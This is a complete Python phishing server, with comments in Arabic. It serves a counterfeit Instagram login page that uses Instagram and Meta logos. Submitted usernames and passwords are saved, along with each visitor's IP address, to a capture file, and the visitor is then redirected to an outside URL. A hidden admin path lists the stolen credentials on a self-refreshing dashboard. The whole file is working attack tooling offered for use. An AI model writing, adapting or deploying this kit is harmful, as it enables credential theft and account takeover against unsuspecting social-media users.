from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs
import datetime
import html
import os

# ============================================================
# الإعدادات (قابلة للتغيير عبر env vars)
# ============================================================
HOST = os.environ.get("HOST", "0.0.0.0")
PORT = int(os.environ.get("PORT", "4040"))

# رابط إعادة التوجيه بعد تسجيل الدخول (قابل للتغيير)
REDIRECT_URL = os.environ.get("REDIRECT_URL", "https://cloudz.fun/login")

# مسار ملف تخزين النتائج (قابل للتغيير)
CAPTURE_FILE = os.environ.get("CAPTURE_FILE", "captured.txt")


# ============================================================
# HTML ديال صفحة تسجيل الدخول
# ============================================================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no, viewport-fit=cover">
<meta name="theme-color" content="#08171d">
<title>Instagram</title>
<style>
/* ═══════════════════════════════════════════════════════
   RESET
   ═══════════════════════════════════════════════════════ */
* {
  margin: 0;
  padding: 0;
  box-sizing: border-box;
  font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
  -webkit-font-smoothing: antialiased;
  -webkit-tap-highlight-color: transparent;
}

/* ═══════════════════════════════════════════════════════
   BODY — Full screen, no scroll
   ═══════════════════════════════════════════════════════ */
html, body {
  height: 100%;
  width: 100%;
  background: #08171d;
  color: #fcfcfc;
  overflow: hidden;
  position: fixed;
  top: 0;
  left: 0;
  right: 0;
  bottom: 0;
  overscroll-behavior: none;
}

body {
  display: flex;
  justify-content: center;
  align-items: center;
  padding: env(safe-area-inset-top, 12px) 12px env(safe-area-inset-bottom, 12px) 12px;
}

/* ═══════════════════════════════════════════════════════
   CONTAINER — Full height, 3 sections
   ═══════════════════════════════════════════════════════ */
.artboard {
  width: 100%;
  max-width: 600px;
  height: 100%;
  max-height: 100vh;
  background: #08171d;
  border-radius: 18px;
  padding: 20px 24px;
  display: flex;
  flex-direction: column;
  overflow: hidden;
}

/* ═══════════════════════════════════════════════════════
   TOP SPACER (flex: 1)
   ═══════════════════════════════════════════════════════ */
.top-spacer {
  flex: 1;
}

/* ═══════════════════════════════════════════════════════
   MIDDLE SECTION — Logo + Form (centered)
   ═══════════════════════════════════════════════════════ */
.middle-section {
  display: flex;
  flex-direction: column;
  align-items: center;
}

.launge {
  text-align: center;
  font-size: 13px;
  color: #323438de;
  cursor: pointer;
  margin-bottom: 20px;
}

/* ═══════════════════════════════════════════════════════
   LOGO
   ═══════════════════════════════════════════════════════ */
.logo {
  text-align: center;
  margin-bottom: 40px;
  width: 100%;
}
.logo img {
  width: 100%;
  max-width: 150px;
  height: auto;
  display: block;
  margin: 0 auto;
}

/* ═══════════════════════════════════════════════════════
   FORM
   ═══════════════════════════════════════════════════════ */
form {
  width: 100%;
}
.input-box {
  margin-bottom: 25px;
}
.input-box input {
  width: 109%;
  height: 56px;
  background: #08171d;
  border: 1px solid #2a3a44;
  border-radius: 13px;
  padding: 0 16px;
  color: #ebebeb;
  font-size: 17px;
  outline: none;
  transition: 0.2s;
  position: relative;
  left: 50%;
  transform: translateX(-50%);
}
.input-box input:focus {
  border-color: #0095f6;
  box-shadow: 0 0 0 3px rgba(0, 149, 246, 0.15);
}
.input-box input::placeholder {
  color: #8e8e8e;
}

/* ═══════════════════════════════════════════════════════
   LOGIN BUTTON
   ═══════════════════════════════════════════════════════ */
.login-btn {
  width: 109%;
  height: 48px;
  border: none;
  background: #0842ff;
  border-radius: 35px;
  color: #f9fafc;
  font-size: 16px;
  font-weight: 600;
  cursor: pointer;
  margin-top: 8px;
  transition: 0.2s;
  position: relative;
  left: 50%;
  transform: translateX(-50%);
}
.login-btn:active {
  transform: translateX(-50%) scale(0.98);
}

/* ═══════════════════════════════════════════════════════
   FORGOT
   ═══════════════════════════════════════════════════════ */
.forgot {
  text-align: center;
  margin-top: 20px;
  font-size: 14px;
  color: #cfcfcf;
  cursor: pointer;
  width: 100%;
  padding: 0 16px;
}

.facebook-btn {
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 8px;
  border: 1px solid #2a3a44;
  border-radius: 35px;
  padding: 12px;
  font-size: 13px;
  font-weight: 600;
  color: #4f3ac7;
  cursor: pointer;
  margin-top: 20px;
  width: 100%;
  padding-left: 20px;
  padding-right: 20px;
}

/* ═══════════════════════════════════════════════════════
   BOTTOM SECTION — Meta
   ═══════════════════════════════════════════════════════ */
.bottom-section {
  flex: 1;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: flex-end;
  padding-bottom: 10px;
}
.bottom-section img {
  width: 60px;
  height: auto;
  opacity: 0.7;
}
.bottom-text {
  font-size: 11px;
  color: #4a5464;
  margin-top: 6px;
  letter-spacing: 0.5px;
  text-align: center;
}

/* ═══════════════════════════════════════════════════════
   RESPONSIVE
   ═══════════════════════════════════════════════════════ */
@media (max-height: 700px) {
  .logo {
    margin-bottom: 28px;
  }
  .logo img {
    max-width: 130px;
  }
  .input-box {
    margin-bottom: 18px;
  }
  .input-box input {
    height: 50px;
    font-size: 15px;
  }
  .login-btn {
    height: 44px;
    font-size: 15px;
  }
  .facebook-btn {
    padding: 10px;
    font-size: 12px;
    margin-top: 18px;
  }
  .forgot {
    margin-top: 12px;
    font-size: 13px;
  }
  .bottom-section img {
    width: 50px;
  }
}

@media (max-height: 600px) {
  .artboard {
    padding: 14px 20px;
  }
  .logo {
    margin-bottom: 20px;
  }
  .logo img {
    max-width: 110px;
  }
  .launge {
    font-size: 11px;
    margin-bottom: 14px;
  }
  .input-box {
    margin-bottom: 14px;
  }
  .input-box input {
    height: 44px;
    font-size: 14px;
  }
  .login-btn {
    height: 40px;
    font-size: 14px;
  }
  .forgot {
    margin-top: 10px;
    font-size: 12px;
  }
  .facebook-btn {
    padding: 8px;
    font-size: 11px;
    margin-top: 14px;
  }
  .bottom-section img {
    width: 40px;
  }
  .bottom-text {
    font-size: 9px;
  }
}
</style>
</head>
<body>

<div class="artboard">

  <!-- ═══ TOP SPACER ═══ -->
  <div class="top-spacer"></div>

  <!-- ═══ MIDDLE — Form in center ═══ -->
  <div class="middle-section">

    <div class="launge">English(US)</div>

    <div class="logo">
      <img src="https://static.vecteezy.com/system/resources/previews/042/148/636/non_2x/instagram-logo-instagram-social-media-icon-free-png.png" alt="Instagram">
    </div>

    <form method="POST" action="/capture">
      <div class="input-box">
        <input type="text" name="email" placeholder="Nom d'utilisateur" required autocomplete="off" autocapitalize="off" spellcheck="false">
      </div>
      <div class="input-box">
        <input type="password" name="password" placeholder="Passwords" required autocomplete="off">
      </div>
      <button type="submit" class="login-btn">Se connecter</button>
    </form>

    <div class="forgot">Forgot Password ?</div>

    <div class="facebook-btn">
      <span>Continuer avec Facebook</span>
    </div>

  </div>

  <!-- ═══ BOTTOM — Meta ═══ -->
  <div class="bottom-section">
    <img src="https://static.xx.fbcdn.net/rsrc.php/v4/yW/r/EK_fa82Ffa5.png" alt="Meta">
    <div class="bottom-text">© 2026 Instagram from Meta</div>
  </div>

</div>

<script>
document.addEventListener('contextmenu', e => e.preventDefault());
</script>

</body>
</html>


"""


# ============================================================
# HTML ديال صفحة النتائج (Glassmorphism)
# ============================================================
ADMIN_HTML = """<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>📥 Captured Results</title>
<style>
  * { margin:0; padding:0; box-sizing:border-box; }

  body {
    font-family: 'Segoe UI', Tahoma, sans-serif;
    min-height: 100vh;
    background: linear-gradient(135deg, #0f0c29, #302b63, #24243e);
    background-attachment: fixed;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 40px 20px;
    color: #fff;
  }

  body::before {
    content: "";
    position: fixed;
    top: -50%; left: -50%;
    width: 200%; height: 200%;
    background:
      radial-gradient(circle at 20% 30%, rgba(0,255,200,0.15), transparent 40%),
      radial-gradient(circle at 80% 70%, rgba(255,0,200,0.15), transparent 40%),
      radial-gradient(circle at 50% 50%, rgba(0,150,255,0.10), transparent 50%);
    animation: float 18s ease-in-out infinite;
    z-index: -1;
  }
  @keyframes float {
    0%,100% { transform: translate(0,0) rotate(0deg); }
    50% { transform: translate(-30px,-30px) rotate(10deg); }
  }

  .glass {
    width: 100%;
    max-width: 1100px;
    background: rgba(255,255,255,0.08);
    backdrop-filter: blur(22px) saturate(180%);
    -webkit-backdrop-filter: blur(22px) saturate(180%);
    border: 1px solid rgba(255,255,255,0.18);
    border-radius: 24px;
    box-shadow:
      0 8px 32px rgba(0,0,0,0.45),
      inset 0 1px 0 rgba(255,255,255,0.25);
    padding: 40px;
  }

  .header {
    display: flex;
    align-items: center;
    justify-content: space-between;
    flex-wrap: wrap;
    gap: 16px;
    margin-bottom: 28px;
    padding-bottom: 20px;
    border-bottom: 1px solid rgba(255,255,255,0.15);
  }

  .title {
    font-size: 2rem;
    font-weight: 700;
    letter-spacing: 0.5px;
    background: linear-gradient(90deg, #00ffc8, #00b3ff, #ff00c8);
    -webkit-background-clip: text;
    background-clip: text;
    -webkit-text-fill-color: transparent;
    text-shadow: 0 0 30px rgba(0,255,200,0.3);
  }

  .badge {
    display: inline-flex;
    align-items: center;
    gap: 8px;
    padding: 10px 20px;
    background: rgba(0,255,200,0.12);
    border: 1px solid rgba(0,255,200,0.35);
    border-radius: 50px;
    font-size: 0.95rem;
    font-weight: 600;
    color: #00ffc8;
    box-shadow: 0 0 20px rgba(0,255,200,0.2);
  }
  .badge .dot {
    width: 10px; height: 10px;
    border-radius: 50%;
    background: #00ffc8;
    box-shadow: 0 0 12px #00ffc8;
    animation: pulse 1.6s ease-in-out infinite;
  }
  @keyframes pulse {
    0%,100% { opacity:1; transform:scale(1); }
    50% { opacity:0.4; transform:scale(1.4); }
  }

  .table-wrap {
    overflow-x: auto;
    border-radius: 16px;
  }

  table {
    width: 100%;
    border-collapse: separate;
    border-spacing: 0 10px;
  }

  thead th {
    text-align: right;
    font-size: 0.85rem;
    text-transform: uppercase;
    letter-spacing: 1px;
    color: rgba(255,255,255,0.55);
    padding: 0 16px 6px;
    font-weight: 600;
  }

  tbody tr {
    background: rgba(255,255,255,0.05);
    border: 1px solid rgba(255,255,255,0.08);
    transition: all 0.25s ease;
  }
  tbody tr:hover {
    background: rgba(0,255,200,0.10);
    transform: translateX(-4px);
    box-shadow: 0 0 24px rgba(0,255,200,0.18);
  }

  tbody td {
    padding: 16px;
    font-size: 0.92rem;
    line-height: 1.6;
    word-break: break-all;
    color: #e8f6ff;
    border-top: 1px solid rgba(255,255,255,0.06);
    border-bottom: 1px solid rgba(255,255,255,0.06);
  }

  tbody td:first-child {
    border-radius: 0 14px 14px 0;
    border-right: 1px solid rgba(255,255,255,0.06);
  }
  tbody td:last-child {
    border-radius: 14px 0 0 14px;
    border-left: 1px solid rgba(255,255,255,0.06);
  }

  .empty {
    text-align: center;
    padding: 60px 20px;
    color: rgba(255,255,255,0.5);
    font-size: 1.1rem;
  }
  .empty .icon { font-size: 3rem; display:block; margin-bottom: 14px; opacity:0.6; }

  .refresher {
    margin-top: 26px;
    text-align: center;
    font-size: 0.85rem;
    color: rgba(255,255,255,0.45);
  }

  ::-webkit-scrollbar { width: 10px; height: 10px; }
  ::-webkit-scrollbar-track { background: rgba(255,255,255,0.05); border-radius: 10px; }
  ::-webkit-scrollbar-thumb {
    background: linear-gradient(180deg, #00ffc8, #00b3ff);
    border-radius: 10px;
  }

  @media (max-width: 640px) {
    .glass { padding: 24px 16px; border-radius: 18px; }
    .title { font-size: 1.4rem; }
    tbody td { padding: 12px; font-size: 0.82rem; }
  }
</style>
</head>
<body>
  <div class="glass">
    <div class="header">
      <h1 class="title">📥 Captured Results</h1>
      <div class="badge"><span class="dot"></span> {count} entries</div>
    </div>

    <div class="table-wrap">
      <table>
        <thead>
          <tr><th>#</th><th>Captured Data</th></tr>
        </thead>
        <tbody>
          {rows}
        </tbody>
      </table>
    </div>

    <div class="refresher">🔄 Auto-refresh every 5 seconds</div>
  </div>

  <script>
    setTimeout(() => location.reload(), 5000);
  </script>
</body>
</html>"""


def save_capture(email, password, ip):
    line = f"[{datetime.datetime.now()}] ip={ip} email={email!r} password={password!r}\n"
    with open(CAPTURE_FILE, "a", encoding="utf-8") as f:
        f.write(line)


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        path = urlparse(self.path).path

        if path == "/favicon.ico":
            self.send_response(204); self.end_headers(); return

        # ✅ صفحة عرض النتائج
        if path == "/adminatrodiits.html":
            try:
                with open(CAPTURE_FILE, "r", encoding="utf-8") as f:
                    content = f.read()
            except FileNotFoundError:
                content = ""

            lines = [l for l in content.splitlines() if l.strip()]

            if lines:
                rows = "".join(
                    f"<tr><td>{i+1}</td><td>{html.escape(l)}</td></tr>\n"
                    for i, l in enumerate(lines)
                )
            else:
                rows = '<tr><td colspan="2" class="empty"><span class="icon">📭</span>No data captured yet.</td></tr>'

            page = ADMIN_HTML.replace("{count}", str(len(lines))).replace("{rows}", rows)
            data = page.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        # ✅ صفحة تسجيل الدخول
        if path in ("/", "/index.html", "/login"):
            data = LOGIN_HTML.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        self.send_response(404); self.end_headers()

    def do_POST(self):
        path = urlparse(self.path).path
        length = int(self.headers.get("Content-Length", 0) or 0)
        raw = self.rfile.read(length).decode("utf-8", errors="replace")
        ctype = self.headers.get("Content-Type", "")

        if path.startswith("/cdn-cgi/") or not raw.strip():
            self.send_response(204); self.end_headers(); return

        data = {}
        if "application/x-www-form-urlencoded" in ctype:
            data = {k: v[0] for k, v in parse_qs(raw).items()}
        elif "application/json" in ctype:
            import json
            try: data = json.loads(raw)
            except Exception: pass

        email = data.get("email") or data.get("username") or data.get("user") or ""
        password = data.get("password") or data.get("pass") or data.get("pwd") or ""

        ip = self.client_address[0]

        if email or password:
            save_capture(email, password, ip)

        self.send_response(302)
        self.send_header("Location", REDIRECT_URL)
        self.end_headers()

    def log_message(self, fmt, *args):
        pass


if __name__ == "__main__":
    print(f"🔥 Serving on http://{HOST}:{PORT}")
    print(f"   الفورم:  http://127.0.0.1:{PORT}/")
    print(f"   النتائج: http://127.0.0.1:{PORT}/adminatrodiits.html")
    print(f"   Redirect: {REDIRECT_URL}")
    print(f"   Capture file: {CAPTURE_FILE}\n")
    HTTPServer((HOST, PORT), Handler).serve_forever()
